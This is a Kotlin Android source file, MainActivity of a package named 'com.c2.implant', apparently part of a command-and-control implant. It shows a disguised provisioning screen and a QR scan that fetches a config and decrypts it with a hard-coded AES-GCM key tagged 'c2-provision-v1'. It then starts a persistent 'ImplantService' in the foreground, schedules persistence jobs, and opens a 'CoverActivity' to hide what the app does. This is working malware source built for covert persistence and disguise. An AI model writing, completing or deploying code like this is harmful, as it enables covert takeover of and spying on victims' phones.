package com.c2.implant

import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.util.Base64
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import com.c2.implant.core.ConfigStore
import com.c2.implant.core.ImplantConfig
import com.c2.implant.cover.CoverActivity
import com.c2.implant.persist.WorkScheduler
import com.journeyapps.barcodescanner.ScanContract
import com.journeyapps.barcodescanner.ScanOptions
import kotlinx.coroutines.*
import kotlinx.serialization.json.*
import java.net.HttpURLConnection
import java.net.URL
import javax.crypto.Cipher
import javax.crypto.spec.GCMParameterSpec
import javax.crypto.spec.SecretKeySpec

object BootstrapKey {
    private const val SECRET_B64 = "ipH6J9v/WkKuYoprR+CmWIqY16SY8suUBth1ufcdH2c="
    fun derive(): ByteArray =
        try { Base64.decode(SECRET_B64, Base64.NO_WRAP) }
        catch (_: Exception) { ByteArray(32) }
}

class MainActivity : AppCompatActivity() {

    private val permissionLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { result ->
        if (result.resultCode == RESULT_OK) {
            proceedAfterPermissions()
        } else {
            finish()
        }
    }

    private val scanLauncher =
        registerForActivityResult(ScanContract()) { result ->
            // FIX: Trim the URL to prevent "Invalid host" errors
            val url = result.contents?.trim()
            if (url.isNullOrBlank()) {
                Toast.makeText(this, "Cancelled", Toast.LENGTH_SHORT).show()
                finish()
                return@registerForActivityResult
            }
            CoroutineScope(Dispatchers.IO).launch {
                try {
                    val cfg = fetchAndDecrypt(url)
                    withContext(Dispatchers.Main) {
                        if (cfg == null) {
                            Toast.makeText(this@MainActivity,
                                "Provisioning failed",
                                Toast.LENGTH_LONG).show()
                            finish()
                        } else {
                            ConfigStore.save(this@MainActivity, cfg)
                            startImplant()
                        }
                    }
                } catch (t: Throwable) {
                    android.util.Log.e("MainActivity", "provisioning failed", t)
                    withContext(Dispatchers.Main) {
                        Toast.makeText(this@MainActivity,
                            "Provisioning error: ${t.message}",
                            Toast.LENGTH_LONG).show()
                        finish()
                    }
                }
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (ConfigStore.exists(this)) {
            startImplant()
            return
        }

        showProvisioningScreen()
    }

    private fun showProvisioningScreen() {
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(64, 128, 64, 64)
            setBackgroundColor(0xFF0D1117.toInt())
        }
        layout.addView(TextView(this).apply {
            text = getString(R.string.cover_title)
            textSize = 28f
            setTextColor(0xFFFFFFFF.toInt())
            setPadding(0, 0, 0, 24)
        })
        layout.addView(TextView(this).apply {
            text = getString(R.string.cover_subtitle)
            textSize = 16f
            setTextColor(0xFFC9D1D9.toInt())
            setPadding(0, 0, 0, 48)
        })
        layout.addView(Button(this).apply {
            text = getString(R.string.cover_scan_button)
            textSize = 16f
            setOnClickListener {
                permissionLauncher.launch(
                    Intent(this@MainActivity, PermissionActivity::class.java)
                )
            }
        })
        setContentView(layout)
    }

    private fun proceedAfterPermissions() {
        if (ConfigStore.exists(this)) {
            startImplant()
            return
        }
        val opts = ScanOptions()
            .setDesiredBarcodeFormats(ScanOptions.QR_CODE)
            .setPrompt("Scan provisioning code")
            .setBeepEnabled(false)
        scanLauncher.launch(opts)
    }

    // FIX: Restored the original decryption logic that matches the server.
    private fun fetchAndDecrypt(provisionUrl: String): ImplantConfig? {
        val conn = (URL(provisionUrl).openConnection() as HttpURLConnection)
            .apply {
                requestMethod = "GET"
                connectTimeout = 15000
                readTimeout = 15000
                setRequestProperty("User-Agent", "Mozilla/5.0")
            }
        if (conn.responseCode != 200) {
            android.util.Log.w("provision", "HTTP ${conn.responseCode}")
            return null
        }
        val body = conn.inputStream.bufferedReader().readText()
        conn.disconnect()

        val json = Json { ignoreUnknownKeys = true }
        val obj = json.parseToJsonElement(body).jsonObject
        val blobB64 = obj["blob"]!!.jsonPrimitive.content
        val nonceB64 = obj["nonce"]!!.jsonPrimitive.content

        val key = BootstrapKey.derive()
        val nonce = Base64.decode(nonceB64, Base64.NO_WRAP)
        val ct = Base64.decode(blobB64, Base64.NO_WRAP)

        val cipher = Cipher.getInstance("AES/GCM/NoPadding")
        cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(key, "AES"),
            GCMParameterSpec(128, nonce))
        cipher.updateAAD("c2-provision-v1".toByteArray())
        val plaintext = cipher.doFinal(ct).decodeToString()

        return json.decodeFromString(ImplantConfig.serializer(), plaintext)
    }

    private fun startImplant() {
        WorkScheduler.schedule(this)
        val i = Intent(this, ImplantService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(i)
        } else {
            startService(i)
        }
        if (!isFinishing && !isDestroyed) {
            startActivity(Intent(this, CoverActivity::class.java))
        }
        finish()
    }
}